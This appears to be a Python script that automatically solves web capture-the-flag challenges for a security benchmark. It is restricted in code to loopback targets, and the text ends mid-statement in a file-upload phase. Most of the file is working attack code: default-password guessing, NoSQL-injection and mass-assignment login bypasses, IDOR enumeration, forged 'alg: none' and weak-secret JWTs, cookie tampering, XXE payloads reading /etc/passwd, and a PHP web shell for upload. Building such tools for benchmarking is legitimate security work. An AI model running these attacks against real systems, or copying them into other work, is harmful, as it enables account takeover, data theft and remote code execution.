#!/usr/bin/env python3
"""Deterministic black-box executor for the XBEN frozen subset (v2).

Protocol (see ../README.md): invoked by runner/run_one.py with BENCH_URL
(loopback only), BENCH_DESCRIPTION and BENCH_TIER=A in the environment.
Prints ONLY the recovered flag to stdout (captured by the parent, never
logged); all progress goes to stderr without response bodies or flags.
Exit 0 = flag printed, 1 = honestly unsolved, 2 = bad invocation/scope.

Design constraints:
- Stdlib only, no model API, no secrets, no subprocess, no filesystem reads
  beyond this file: the only way to learn the flag is over HTTP from the
  target. BENCH_ID is deliberately ignored (no per-challenge solutions,
  no memorised answers); FLAG/flag env vars are dropped unread. Probes are
  generic per vulnerability class, driven by crawling the target.
- Scope is enforced in code: BENCH_URL must be http(s) on a loopback host,
  redirects/requests never leave that exact origin. XSS payloads exfiltrate
  only back into the target application itself (no external channel).
- Bounded: internal deadline (default 25 min, hard cap 29) and a request
  cap, both below the parent's 30-minute kill.

v2 (after frozen-subset run#5: 0/9 solved, 3 infra-fail): authenticated
sessions are tracked and actually used by later phases (v1 probed with the
first two sessions, often anon+registered, even after a default-credential
login succeeded); JS/API/OpenAPI discovery; CSRF-fresh form submission;
mass-assignment registration; GraphQL introspection-driven field probing;
real deserialization payloads (pickle/PHP-object/Node/YAML/Flask-session);
XXE; header/cookie/path injection points; encoding-bypass payload variants
for LFI/command/SSTI; XSS in-app exfiltration with bot-wait re-crawls;
flag extraction through entity/URL/hex/base64/unicode-escape encodings.
"""
import base64
import hashlib
import hmac
import html
import http.cookiejar
import json
import os
import re
import secrets
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from html.parser import HTMLParser

LOOPBACK_HOSTS = {"127.0.0.1", "localhost", "::1"}
FLAG_UUID_RE = re.compile(
    r"flag\{[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-"
    r"[0-9a-fA-F]{4}-[0-9a-fA-F]{12}\}")
FLAG_RE = re.compile(r"flag\{[A-Za-z0-9_!.\-]{4,200}\}")
PLACEHOLDERS = {"example", "test", "xxxx", "your_flag", "flag_here", "uuid",
                "placeholder", "redacted", "example_flag"}


def _flag_in(text):
    if not text:
        return None
    m = FLAG_UUID_RE.search(text)
    if m:
        return m.group(0)
    for m in FLAG_RE.finditer(text):
        inner = m.group(0)[5:-1].lower()
        if inner not in PLACEHOLDERS and "..." not in inner and "*" not in inner:
            return m.group(0)
    return None


def find_flag(text, _depth=0):
    """Return a plausible flag from response text, or None.

    The harness injects flag{<uuid4>}, so UUID-shaped matches win; generic
    matches are a fallback with obvious placeholders rejected. Encoded
    renderings are unwrapped one level: HTML entities, URL-encoding,
    \\uXXXX escapes, base64 blobs (php://filter LFI) and hex blobs.
    """
    if not text:
        return None
    flag = _flag_in(text)
    if flag or _depth:
        return flag
    variants = [html.unescape(text), urllib.parse.unquote(text)]
    if "\\u" in text:
        variants.append(re.sub(
            r"\\u([0-9a-fA-F]{4})",
            lambda m: chr(int(m.group(1), 16)), text))
    if "&#" in text:
        variants.append(re.sub(
            r"&#x?([0-9a-fA-F]+);",
            lambda m: chr(int(m.group(1), 16 if "x" in m.group(0) else 10))
            if int(m.group(1), 16 if "x" in m.group(0) else 10) < 0x110000
            else "", text))
    for variant in variants:
        flag = _flag_in(variant)
        if flag:
            return flag
    for blob in re.findall(r"[A-Za-z0-9+/=_-]{24,}", text):
        padded = blob.replace("-", "+").replace("_", "/")
        try:
            decoded = base64.b64decode(
                padded + "=" * (-len(padded) % 4)).decode("utf-8", "ignore")
        except Exception:
            continue
        flag = _flag_in(decoded)
        if flag:
            return flag
    for blob in re.findall(r"(?:[0-9a-fA-F]{2}){16,}", text):
        try:
            flag = _flag_in(bytes.fromhex(blob).decode("utf-8", "ignore"))
        except Exception:
            continue
        if flag:
            return flag
    return None


class Found(Exception):
    def __init__(self, flag):
        self.flag = flag


class Budget(Exception):
    pass


def log(msg):
    print(f"[executor] {msg}", file=sys.stderr, flush=True)


class _Redirect(urllib.request.HTTPRedirectHandler):
    """Follow redirects only within the original loopback origin."""

    def __init__(self, origin):
        self.origin = origin

    def redirect_request(self, req, fp, code, msg, headers, newurl):
        p = urllib.parse.urlsplit(newurl)
        if (p.scheme, p.hostname, p.port) != self.origin:
            return None  # surfaces as HTTPError; body still scanned
        return super().redirect_request(req, fp, code, msg, headers, newurl)


class Session:
    def __init__(self, client, name):
        self.client = client
        self.name = name
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.jar),
            _Redirect(client.origin))

    def cookies(self):
        return {c.name: c.value for c in self.jar}

    def request(self, method, url, data=None, json_body=None, headers=None,
                raw=None, content_type=None):
        c = self.client
        c.check_budget()
        p = urllib.parse.urlsplit(url)
        if (p.scheme, p.hostname, p.port) != c.origin:
            raise ValueError(f"out-of-scope URL refused: {p.hostname}")
        body, hdrs = raw, {"User-Agent": "xben-executor/2.0",
                           "Accept": "text/html,application/json,*/*"}
        if json_body is not None:
            body = json.dumps(json_body).encode()
            hdrs["Content-Type"] = "application/json"
        elif data is not None:
            body = urllib.parse.urlencode(data, doseq=True).encode()
            hdrs["Content-Type"] = "application/x-www-form-urlencoded"
        if content_type:
            hdrs["Content-Type"] = content_type
        if headers:
            hdrs.update(headers)
        req = urllib.request.Request(url, data=body, headers=hdrs,
                                     method=method)
        c.requests += 1
        try:
            with self.opener.open(req, timeout=c.timeout) as resp:
                text = resp.read(2_000_000).decode("utf-8", "replace")
                status, final = resp.status, resp.geturl()
                resp_headers = dict(resp.headers.items())
        except urllib.error.HTTPError as e:
            text = e.read(2_000_000).decode("utf-8", "replace")
            status, final = e.code, e.geturl()
            resp_headers = dict(e.headers.items()) if e.headers else {}
        except (urllib.error.URLError, ConnectionError, TimeoutError, OSError):
            return 0, url, "", {}
        flag = find_flag(text) or find_flag(json.dumps(resp_headers)) or \
            find_flag(";".join(f"{k}={v}" for k, v in self.cookies().items()))
        if flag:
            raise Found(flag)
        return status, final, text, resp_headers


class PageParser(HTMLParser):
    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.links, self.forms, self.scripts = [], [], []
        self._form = None
        self._select = None

    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        if tag == "a" and a.get("href"):
            self.links.append(a["href"])
        elif tag == "script" and a.get("src"):
            self.scripts.append(a["src"])
            self.links.append(a["src"])
        elif tag == "link" and a.get("href"):
            self.links.append(a["href"])
        elif tag == "meta" and (a.get("http-equiv") or "").lower() == "refresh":
            m = re.search(r"url=([^;]+)", a.get("content", ""), re.I)
            if m:
                self.links.append(m.group(1).strip(" '\""))
        elif tag == "form":
            self._form = {"action": a.get("action", ""), "method":
                          (a.get("method") or "get").lower(),
                          "enctype": a.get("enctype", ""), "fields": []}
            self.forms.append(self._form)
        elif tag in ("input", "textarea", "select") and self._form is not None:
            if a.get("name"):
                field = {"name": a["name"],
                         "type": (a.get("type") or
                                  ("select" if tag == "select" else
                                   "textarea" if tag == "textarea"
                                   else "text")).lower(),
                         "value": a.get("value", ""), "options": []}
                self._form["fields"].append(field)
                self._select = field if tag == "select" else None
        elif tag == "option" and self._select is not None:
            if a.get("value"):
                self._select["options"].append(a["value"])

    def handle_endtag(self, tag):
        if tag == "form":
            self._form = None
        elif tag == "select":
            self._select = None


COMMON_PATHS = [
    "/", "/robots.txt", "/sitemap.xml", "/flag", "/flag.txt", "/api/flag",
    "/admin", "/admin/", "/admin/flag", "/admin/users", "/dashboard",
    "/login", "/register", "/signup", "/signin", "/profile", "/account",
    "/settings", "/users", "/user", "/api/users", "/api/user", "/api/me",
    "/me", "/search", "/graphql", "/api/graphql", "/upload", "/files",
    "/download", "/.env", "/secret", "/private", "/debug", "/console",
    "/home", "/index.php", "/admin.php", "/login.php", "/register.php",
    "/dashboard.php", "/profile.php", "/search.php", "/upload.php",
    "/api/docs", "/swagger", "/swagger.json", "/openapi.json",
    "/api/openapi.json", "/.git/HEAD", "/.git/config", "/config.php",
    "/config.php.bak", "/index.php.bak", "/backup", "/actuator",
    "/actuator/env", "/posts", "/notes", "/comments", "/products",
    "/api/products", "/api/posts", "/api/notes", "/report", "/contact",
    "/feedback", "/guestbook", "/board", "/forum", "/messages",
]
DEFAULT_CREDS = [
    ("admin", "admin"), ("admin", "password"), ("admin", "admin123"),
    ("admin", "123456"), ("admin", "admin1234"), ("admin", "password123"),
    ("admin", "letmein"), ("admin", "changeme"), ("admin", "secret"),
    ("admin", "root"), ("administrator", "administrator"),
    ("administrator", "password"), ("administrator", "admin"),
    ("test", "test"), ("test", "password"), ("guest", "guest"),
    ("user", "user"), ("user", "password"), ("demo", "demo"),
    ("root", "root"), ("root", "toor"), ("root", "password"),
    ("admin@example.com", "admin"), ("admin@example.com", "password"),
    ("admin@admin.com", "admin"), ("admin@localhost", "admin"),
]
FLAG_PATHS = ["/flag", "/flag.txt", "/app/flag", "/app/flag.txt", "flag",
              "flag.txt", "../flag", "../flag.txt", "../../flag.txt"]
CAT = "cat /flag /flag.txt /app/flag* ./flag* ../flag* 2>/dev/null"
JS_PATH_RE = re.compile(r"""["'`](/(?:api|admin|auth|users?|graphql|login|"""
                        r"""register|posts?|notes?|files?|upload|search|"""
                        r"""profile|dashboard|flag)[A-Za-z0-9_./-]*)["'`]""")


class Client:
    def __init__(self, base, budget_seconds, max_requests):
        p = urllib.parse.urlsplit(base)
        if p.scheme not in ("http", "https") or p.hostname not in LOOPBACK_HOSTS:
            raise ValueError("BENCH_URL must be http(s) on a loopback host")
        self.base = base if base.endswith("/") else base + "/"
        self.origin = (p.scheme, p.hostname, p.port)
        self.deadline = time.monotonic() + budget_seconds
        self.max_requests = max_requests
        self.requests = 0
        self.timeout = 8
        self.sessions = {}
        self.authed = []         # session names known to be logged in
        self.forms = []          # (page_url, form)
        self.links = set()
        self.api_paths = set()   # discovered /api/... style paths
        self.visited = set()
        self.username = "u" + secrets.token_hex(4)
        self.password = "Pw!" + secrets.token_hex(6)

    def check_budget(self):
        if time.monotonic() > self.deadline or self.requests >= self.max_requests:
            raise Budget()

    def session(self, name):
        if name not in self.sessions:
            self.sessions[name] = Session(self, name)
        return self.sessions[name]

    def mark_authed(self, sess):
        if sess.name not in self.authed:
            self.authed.append(sess.name)
            log(f"authenticated session: {sess.name}")

    def best_sessions(self, limit=2):
        """Logged-in sessions first (v1 probed anon even after a login)."""
        names = list(self.authed)
        for name in ("registered", "anon"):
            if name in self.sessions and name not in names:
                names.append(name)
        if not names:
            names = ["anon"]
        return [self.session(n) for n in names[:limit]]

    def url(self, path):
        return urllib.parse.urljoin(self.base, path)

    def same_origin(self, url):
        p = urllib.parse.urlsplit(url)
        return (p.scheme, p.hostname, p.port) == self.origin

    # -- discovery ------------------------------------------------------
    def absorb(self, page_url, text):
        new_links = []
        if not text:
            return new_links
        parser = PageParser()
        try:
            parser.feed(text)
        except Exception:
            pass
        candidates = list(parser.links)
        # Paths referenced from inline JS / JSON bodies (fetch, axios...).
        candidates += JS_PATH_RE.findall(text)
        for href in candidates:
            if href.startswith(("javascript:", "mailto:", "tel:", "data:")):
                continue
            u = urllib.parse.urljoin(page_url, href)
            u = urllib.parse.urldefrag(u)[0]
            if not self.same_origin(u):
                continue
            path = urllib.parse.urlsplit(u).path
            if path.startswith("/api/") or "graphql" in path:
                self.api_paths.add(path)
            if u not in self.links:
                self.links.add(u)
                new_links.append(u)
        for form in parser.forms:
            key = (urllib.parse.urljoin(page_url, form["action"]),
                   form["method"],
                   tuple(f["name"] for f in form["fields"]))
            if not any((urllib.parse.urljoin(pu, f["action"]), f["method"],
                        tuple(x["name"] for x in f["fields"])) == key
                       for pu, f in self.forms):
                self.forms.append((page_url, form))
        return new_links

    def get(self, sess, url, **kw):
        status, final, text, _ = sess.request("GET", url, **kw)
        if text:
            self.absorb(final, text)
        return status, final, text

    def crawl(self, sess, seeds, max_pages=60):
        """BFS; links discovered on a page jump ahead of guessed seeds."""
        queue = [(self.url(s) if s.startswith("/") else s, 0) for s in seeds]
        seen = 0
        while queue and seen < max_pages:
            url, depth = queue.pop(0)
            key = (sess.name, url)
            if key in self.visited or not self.same_origin(url):
                continue
            if re.search(r"\.(png|jpe?g|gif|svg|ico|css|woff2?|ttf|map)$",
                         urllib.parse.urlsplit(url).path, re.I):
                continue
            self.visited.add(key)
            seen += 1
            status, final, text = self.get(sess, url)
            if status and text and depth < 4:
                fresh = [(link, depth + 1)
                         for link in self.absorb(final, text)
                         if (sess.name, link) not in self.visited]
                queue = fresh + queue

    # -- forms ----------------------------------------------------------
    def fill(self, form, overrides=None):
        data = {}
        for f in form["fields"]:
            name, low = f["name"], f["name"].lower()
            if f["type"] in ("submit", "button", "image", "file"):
                continue
            if f["type"] == "hidden" or f["value"]:
                data[name] = f["value"]
            elif f["type"] == "select" and f.get("options"):
                data[name] = f["options"][0]
            elif "pass" in low:
                data[name] = self.password
            elif "mail" in low or f["type"] == "email":
                data[name] = f"{self.username}@example.invalid"
            elif any(k in low for k in ("user", "login", "name", "account")):
                data[name] = self.username
            elif f["type"] == "number" or low in ("id", "age", "qty",
                                                  "quantity", "amount"):
                data[name] = "1"
            elif f["type"] == "checkbox":
                data[name] = "on"
            elif f["type"] == "date":
                data[name] = "2024-01-01"
            elif f["type"] in ("url",) or "url" in low or "link" in low:
                data[name] = self.base
            elif f["type"] == "tel" or "phone" in low:
                data[name] = "5550100"
            else:
                data[name] = "test"
        if overrides:
            data.update(overrides)
        return data

    def _fresh_form(self, sess, page_url, form):
        """Re-fetch the form page in this session for fresh CSRF/hidden
        values (a form discovered as anon rarely submits as another user)."""
        try:
            status, final, text = self.get(sess, page_url)
        except Budget:
            raise
        except Exception:
            return form
        if not text:
            return form
        parser = PageParser()
        try:
            parser.feed(text)
        except Exception:
            return form
        want = (urllib.parse.urljoin(page_url, form["action"]),
                tuple(f["name"] for f in form["fields"]))
        for cand in parser.forms:
            if (urllib.parse.urljoin(final, cand["action"]),
                    tuple(f["name"] for f in cand["fields"])) == want:
                return cand
        return form

    def submit(self, sess, page_url, form, overrides=None, extra=None):
        form = self._fresh_form(sess, page_url, form)
        action = urllib.parse.urljoin(page_url, form["action"] or page_url)
        if not self.same_origin(action):
            return 0, action, ""
        data = self.fill(form, overrides)
        if extra:
            data.update(extra)
        if form["method"] == "post":
            status, final, text, _ = sess.request("POST", action, data=data)
        else:
            sep = "&" if "?" in action else "?"
            status, final, text, _ = sess.request(
                "GET", action + sep + urllib.parse.urlencode(data))
        if text:
            self.absorb(final, text)
        return status, final, text

    def auth_forms(self, kind):
        out = []
        for page, form in self.forms:
            action = urllib.parse.urljoin(page, form["action"] or page).lower()
            page_low = page.lower()
            has_pw = any(f["type"] == "password" for f in form["fields"])
            if not has_pw:
                continue
            blob = action + " " + page_low
            if kind == "register" and any(
                    k in blob for k in ("register", "signup", "sign-up",
                                        "create")):
                out.append((page, form))
            if kind == "login" and not any(
                    k in blob for k in ("register", "signup", "sign-up")):
                out.append((page, form))
        return out

    @staticmethod
    def looks_logged_in(status, final, text):
        low = (text or "").lower()
        if any(k in low for k in ("logout", "log out", "sign out",
                                  "dashboard", "welcome", "my profile",
                                  "admin panel", "logged in")):
            return True
        if any(k in low for k in ("invalid", "incorrect", "failed",
                                  "wrong password", "denied")):
            return False
        return bool(status in (200, 302) and
                    any(k in final.lower() for k in
                        ("dashboard", "admin", "profile", "home", "account"))
                    and "login" not in final.lower())

    def phase_auth(self):
        log("phase: auth (register + mass-assignment + default credentials)")
        # Register a fresh account if offered, then use it. Second attempt
        # adds privilege fields (mass assignment) under a fresh username.
        for page, form in self.auth_forms("register")[:3]:
            for extra in (None, {"role": "admin", "isAdmin": "true",
                                 "is_admin": "1", "admin": "true",
                                 "role_id": "1", "is_staff": "1",
                                 "privilege": "admin", "level": "99"}):
                sess = self.session("registered" if extra is None
                                    else "massassign")
                overrides = None
                if extra:
                    uname = "u" + secrets.token_hex(4)
                    overrides = {f["name"]: uname for f in form["fields"]
                                 if any(k in f["name"].lower() for k in
                                        ("user", "login", "name", "mail"))}
                status, final, text = self.submit(sess, page, form,
                                                  overrides, extra)
                if not self.looks_logged_in(status, final, text):
                    for lp, lf in self.auth_forms("login")[:2]:
                        s2, f2, t2 = self.submit(sess, lp, lf, overrides)
                        if self.looks_logged_in(s2, f2, t2):
                            status, final, text = s2, f2, t2
                            break
                if self.looks_logged_in(status, final, text):
                    self.mark_authed(sess)
                    self.crawl(sess, COMMON_PATHS, max_pages=45)
                    if extra:
                        return
                    # Normal registration worked; still try the
                    # mass-assignment variant for a privileged account.
        # Default credentials, one fresh session per attempt.
        for page, form in self.auth_forms("login")[:3]:
            user_field = next((f["name"] for f in form["fields"]
                               if f["type"] != "password"
                               and f["type"] not in ("hidden", "submit")),
                              None)
            pw_field = next((f["name"] for f in form["fields"]
                             if f["type"] == "password"), None)
            if not user_field or not pw_field:
                continue
            emailish = "mail" in user_field.lower()
            creds = [c for c in DEFAULT_CREDS
                     if ("@" in c[0]) == emailish] or DEFAULT_CREDS
            for i, (user, pw) in enumerate(creds):
                sess = self.session(f"default-{i}")
                before = sess.cookies()
                status, final, text = self.submit(
                    sess, page, form, {user_field: user, pw_field: pw})
                if self.looks_logged_in(status, final, text) or (
                        sess.cookies() != before and status in (200, 302)
                        and "login" not in final.lower()):
                    log(f"default credentials accepted for user {user!r}")
                    self.mark_authed(sess)
                    self.crawl(sess, COMMON_PATHS, max_pages=55)
                    return
        # JSON login/register endpoints: default creds, mass assignment,
        # NoSQL operator injection. Discovered API paths first.
        login_paths = [p for p in sorted(self.api_paths)
                       if "login" in p or "auth" in p]
        login_paths += ["/login", "/api/login", "/auth/login",
                        "/api/auth/login", "/api/signin", "/signin"]
        for path in dict.fromkeys(login_paths):
            for user, pw in DEFAULT_CREDS[:8]:
                for keys in (("username", "password"), ("email", "password"),
                             ("user", "pass")):
                    sess = self.session("json")
                    status, final, text, _ = sess.request(
                        "POST", self.url(path),
                        json_body={keys[0]: user, keys[1]: pw})
                    if self.looks_logged_in(status, final, text) or \
                            '"token"' in (text or ""):
                        self.mark_authed(sess)
                        self.crawl(sess, COMMON_PATHS, max_pages=40)
                        return
            for payload in ({"username": {"$ne": None},
                             "password": {"$ne": None}},
                            {"username": "admin",
                             "password": {"$ne": None}},
                            {"username": {"$gt": ""},
                             "password": {"$gt": ""}},
                            {"username": {"$regex": "^a"},
                             "password": {"$regex": ".*"}},
                            {"email": {"$ne": None},
                             "password": {"$ne": None}},
                            {"username": "admin", "password": ["x"]}):
                sess = self.session("nosqli")
                status, final, text, _ = sess.request(
                    "POST", self.url(path), json_body=payload)
                if self.looks_logged_in(status, final, text) or \
                        '"token"' in (text or ""):
                    self.mark_authed(sess)
                    self.crawl(sess, COMMON_PATHS, max_pages=40)
                    return
        for path in ("/register", "/api/register", "/api/auth/register",
                     "/signup", "/api/signup"):
            sess = self.session("massassign")
            status, final, text, _ = sess.request(
                "POST", self.url(path), json_body={
                    "username": "u" + secrets.token_hex(4),
                    "email": f"u{secrets.token_hex(3)}@example.invalid",
                    "password": self.password, "role": "admin",
                    "isAdmin": True, "is_admin": True, "admin": True})
            if self.looks_logged_in(status, final, text) or \
                    '"token"' in (text or ""):
                self.mark_authed(sess)
                self.crawl(sess, COMMON_PATHS, max_pages=40)
                return

    # -- injection points -------------------------------------------------
    def points(self):
        """[(method, url, params, field)] from forms and query links."""
        out, seen = [], set()
        for page, form in self.forms:
            action = urllib.parse.urljoin(page, form["action"] or page)
            if not self.same_origin(action):
                continue
            base = self.fill(form)
            for f in form["fields"]:
                if f["type"] in ("submit", "button", "image", "file",
                                 "hidden", "checkbox", "radio"):
                    continue
                key = (form["method"], urllib.parse.urlsplit(action).path,
                       f["name"])
                if key not in seen:
                    seen.add(key)
                    out.append((form["method"], action, dict(base), f["name"]))
        for link in sorted(self.links):
            p = urllib.parse.urlsplit(link)
            qs = dict(urllib.parse.parse_qsl(p.query))
            for field in qs:
                key = ("get", p.path, field)
                if key not in seen:
                    seen.add(key)
                    out.append(("get", urllib.parse.urlunsplit(
                        (p.scheme, p.netloc, p.path, "", "")), dict(qs), field))
        return out[:80]

    def send_point(self, sess, point, value):
        method, url, params, field = point
        params = dict(params, **{field: value})
        if method == "post":
            status, final, text, _ = sess.request("POST", url, data=params)
        else:
            status, final, text, _ = sess.request(
                "GET", url + "?" + urllib.parse.urlencode(params))
        if text:
            self.absorb(final, text)
        return status, final, text

    @staticmethod
    def rank(points, hints):
        def score(pt):
            field = pt[3].lower()
            path = urllib.parse.urlsplit(pt[1]).path.lower()
            return -sum(2 for h in hints if h in field) - \
                sum(1 for h in hints if h in path)
        return sorted(points, key=score)

    def probe_points(self, phase, hints, payloads, max_points=22):
        log(f"phase: {phase}")
        pts = self.rank(self.points(), hints)[:max_points]
        sessions = self.best_sessions(2)
        for idx, point in enumerate(pts):
            # Top points get both sessions; the rest use the best one so
            # the request budget covers more points/payloads.
            use = sessions if idx < 6 else sessions[:1]
            for payload in payloads:
                for sess in use:
                    self.send_point(sess, point, payload)

    def json_points(self):
        """Discovered API paths worth JSON-body probing."""
        paths = [p for p in sorted(self.api_paths)
                 if not re.search(r"\.(js|css|png|jpg)$", p)]
        return paths[:25]

    # -- phases -----------------------------------------------------------
    def phase_api(self):
        log("phase: api/openapi discovery")
        sess = self.best_sessions(1)[0]
        for path in ("/openapi.json", "/api/openapi.json", "/swagger.json",
                     "/api/docs", "/api", "/api/v1"):
            status, final, text = self.get(sess, self.url(path))
            if text and '"paths"' in text:
                try:
                    spec = json.loads(text)
                    for api_path in (spec.get("paths") or {}):
                        concrete = re.sub(r"\{[^}]+\}", "1", api_path)
                        self.api_paths.add(concrete)
                        self.get(sess, self.url(concrete))
                except Exception:
                    pass
        for path in self.json_points():
            concrete = re.sub(r"/\d+(/|$)", "/1\\1", path)
            self.get(sess, self.url(concrete))
            if any(k in path for k in ("search", "query", "filter", "find")):
                for payload in ({"q": {"$ne": None}},
                                {"username": {"$ne": None}},
                                {"id": {"$gt": 0}}):
                    sess.request("POST", self.url(path), json_body=payload)

    def phase_idor(self):
        log("phase: idor / numeric-id enumeration")
        templates = ["/users/{i}", "/user/{i}", "/api/users/{i}",
                     "/api/user/{i}", "/profile/{i}", "/account/{i}",
                     "/posts/{i}", "/post/{i}", "/notes/{i}", "/note/{i}",
                     "/documents/{i}", "/files/{i}", "/orders/{i}",
                     "/admin/users/{i}", "/api/v1/users/{i}",
                     "/messages/{i}", "/tickets/{i}", "/invoices/{i}"]
        sess = self.best_sessions(1)[0]
        for link in sorted(self.links) + [self.url(p)
                                          for p in self.json_points()]:
            p = urllib.parse.urlsplit(link)
            if re.search(r"/\d+(/|$)", p.path):
                templates.append(re.sub(r"/\d+", "/{i}", p.path, count=1))
            qs = dict(urllib.parse.parse_qsl(p.query))
            for field, val in qs.items():
                if val.isdigit():
                    for i in range(0, 26):
                        q = dict(qs, **{field: str(i)})
                        self.get(sess, urllib.parse.urlunsplit(
                            (p.scheme, p.netloc, p.path,
                             urllib.parse.urlencode(q), "")))
        for tmpl in dict.fromkeys(templates):
            for i in range(0, 26):
                self.get(sess, self.url(tmpl.format(i=i)))
        # Profile/role update via PUT/PATCH on likely self endpoints.
        for path in ("/api/me", "/api/profile", "/profile", "/api/user",
                     "/api/users/1", "/users/1"):
            for method in ("PUT", "PATCH", "POST"):
                sess.request(method, self.url(path), json_body={
                    "role": "admin", "isAdmin": True, "is_admin": True,
                    "admin": True, "id": 1})
        self.crawl(sess, COMMON_PATHS, max_pages=30)

    def phase_graphql(self):
        log("phase: graphql / nosqli probes")
        sessions = self.best_sessions(2)
        paths = [p for p in sorted(self.api_paths) if "graphql" in p] + \
            ["/graphql", "/api/graphql", "/query", "/api/query",
             "/api/v1/graphql"]
        introspection = (
            "{__schema{queryType{fields{name args{name type{name kind "
            "ofType{name}}}} mutationType{fields{name}}}}")
        discovered = []
        for path in dict.fromkeys(paths):
            for sess in sessions:
                status, final, text, _ = sess.request(
                    "POST", self.url(path), json_body={"query": introspection})
                if text and "__schema" in text or (text and '"fields"' in text):
                    discovered += re.findall(r'"name"\s*:\s*"([A-Za-z_]\w*)"',
                                             text or "")
        # Query every discovered field name (introspection-driven), plus
        # the usual guesses, with flag-ish subselections and id arguments.
        guesses = ["flag", "getFlag", "secret", "me", "users", "user",
                   "admin", "posts", "notes", "profile", "currentUser",
                   "allUsers", "flagText", "hidden", "private"]
        fields = list(dict.fromkeys(
            [f for f in discovered if not f.startswith("__")] + guesses))
        sub = "{id username email name role flag content title}"
        queries = []
        for f in fields[:40]:
            queries += [f"{{{f}}}", f"{{{f}{sub}}}",
                        f"{{{f}(id:1){sub}}}",
                        f'{{{f}(username:"admin"){sub}}}']
        queries += ["{admin{flag}}", "{me{id username email role flag}}"]
        for path in dict.fromkeys(paths):
            for q in queries:
                sessions[0].request("POST", self.url(path),
                                    json_body={"query": q})
            # Batching + GET transport sometimes bypass naive filters.
            sessions[0].request("POST", self.url(path), json_body=[
                {"query": "{flag}"}, {"query": "{me{id role flag}}"}])
            self.get(sessions[0], self.url(path) + "?query=" +
                     urllib.parse.quote("{flag}"))
        # Form-style NoSQL operator injection on login-ish fields.
        for page, form in self.auth_forms("login")[:2]:
            action = urllib.parse.urljoin(page, form["action"] or page)
            user_field = next((f["name"] for f in form["fields"]
                               if f["type"] != "password"
                               and f["type"] not in ("hidden", "submit")),
                              "username")
            pw_field = next((f["name"] for f in form["fields"]
                             if f["type"] == "password"), "password")
            for data in ({f"{user_field}[$ne]": "x", f"{pw_field}[$ne]": "x"},
                         {user_field: "admin", f"{pw_field}[$ne]": "x"},
                         {f"{user_field}[$regex]": "^a",
                          f"{pw_field}[$regex]": ".*"},
                         {user_field: "admin", f"{pw_field}[$gt]": ""}):
                sess = self.session("nosqli-form")
                status, final, text, _ = sess.request("POST", action,
                                                      data=data)
                if self.looks_logged_in(status, final, text):
                    self.mark_authed(sess)
                    self.crawl(sess, COMMON_PATHS, max_pages=40)
                    return

    def phase_jwt_and_deser(self):
        log("phase: jwt / cookie tampering / deserialization")
        targets = ["/admin", "/dashboard", "/flag", "/profile", "/api/me",
                   "/api/users", "/"]
        weak = ["secret", "password", "key", "jwt", "admin", "test",
                "secretkey", "secret_key", "supersecret", "changeme",
                "123456", "default", "flask", "django", "laravel",
                "your-256-bit-secret", "s3cr3t", "private", "token",
                "secret123", "mysecret", "dev", "development", "keyboard cat"]
        seen_cookies = {}
        for sess in list(self.sessions.values()):
            seen_cookies.update(sess.cookies())
        # Also probe common state-cookie names even if never set.
        for name in ("session", "data", "user", "auth", "token", "role",
                     "isAdmin", "admin", "state", "prefs", "remember"):
            seen_cookies.setdefault(name, "")
        deser_payloads = _deser_payloads()
        for name, value in seen_cookies.items():
            variants = list(deser_payloads)
            parts = value.split(".")
            if len(parts) == 3:  # JWT
                try:
                    payload = json.loads(base64.urlsafe_b64decode(
                        parts[1] + "=" * (-len(parts[1]) % 4)))
                except Exception:
                    payload = {}
                if isinstance(payload, dict):
                    claim_sets = [{"role": "admin", "isAdmin": True,
                                   "admin": True, "is_admin": True,
                                   "username": "admin", "id": 1,
                                   "user_id": 1},
                                  {"role": "admin"}, {"id": 1}]
                    for changes in claim_sets:
                        forged = dict(payload, **changes)
                        body = _b64url(json.dumps(
                            forged, separators=(",", ":")).encode())
                        for alg in ("none", "None", "NONE", "nOnE"):
                            head = _b64url(json.dumps(
                                {"alg": alg, "typ": "JWT"},
                                separators=(",", ":")).encode())
                            variants.append(f"{head}.{body}.")
                        for secret in weak:
                            head = _b64url(json.dumps(
                                {"alg": "HS256", "typ": "JWT"},
                                separators=(",", ":")).encode())
                            sig = _b64url(hmac.new(
                                secret.encode(), f"{head}.{body}".encode(),
                                hashlib.sha256).digest())
                            variants.append(f"{head}.{body}.{sig}")
            # Flask/itsdangerous session cookie: payload.signature, try
            # weak secrets to re-sign an admin-flipped payload.
            if value.count(".") >= 1 and not value.startswith("eyJ"):
                variants += _flask_forgeries(value, weak)
            # Plain / JSON / base64 / PHP-serialized role flips.
            variants += _role_flips(value)
            sess = self.session("tamper")
            for variant in dict.fromkeys(variants):
                for path in targets[:4]:
                    sess.request("GET", self.url(path), headers={
                        "Cookie": urllib.parse.quote(
                            f"{name}={variant}", safe="=;")})
        # Deserialization payloads through form fields and JSON APIs too.
        pts = self.rank(self.points(),
                        ("data", "session", "token", "object", "state",
                         "user", "prefs", "input"))[:8]
        for point in pts:
            for payload in deser_payloads:
                self.send_point(self.best_sessions(1)[0], point, payload)
        for path in self.json_points()[:10]:
            for payload in deser_payloads[:6]:
                self.best_sessions(1)[0].request(
                    "POST", self.url(path), json_body={"data": payload})

    def phase_xxe(self):
        log("phase: xxe")
        sess = self.best_sessions(1)[0]
        for target in ("/flag", "/flag.txt", "/app/flag.txt", "/etc/passwd"):
            xml = ('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM '
                   f'"file://{target}">]><r><name>&x;</name>'
                   "<username>&x;</username><data>&x;</data></r>")
            for path in ["/api/xml", "/xml", "/upload", "/api/upload",
                         "/import", "/api/import"] + self.json_points()[:6]:
                sess.request("POST", self.url(path), raw=xml.encode(),
                             content_type="application/xml")
        pts = self.rank(self.points(), ("xml", "data", "input", "content"))[:5]
        for point in pts:
            self.send_point(sess, point,
                            '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x '
                            'SYSTEM "file:///flag">]><r>&x;</r>')

    def phase_upload(self):
        log("phase: file upload")
        shell = "<?php system($_GET['c']); ?>"
        sess = self.best_sessions(1)[0]
        for page, form in self.forms:
            file_fields = [f for f in form["fields"] if f["type"] == "file"]
            if not file_fields:
                continue
            action = urllib.parse.urljoin(page, form["action"] or page)
            for fname, content, ctype in (
                    ("shell.php", shell, "image/jpeg"),
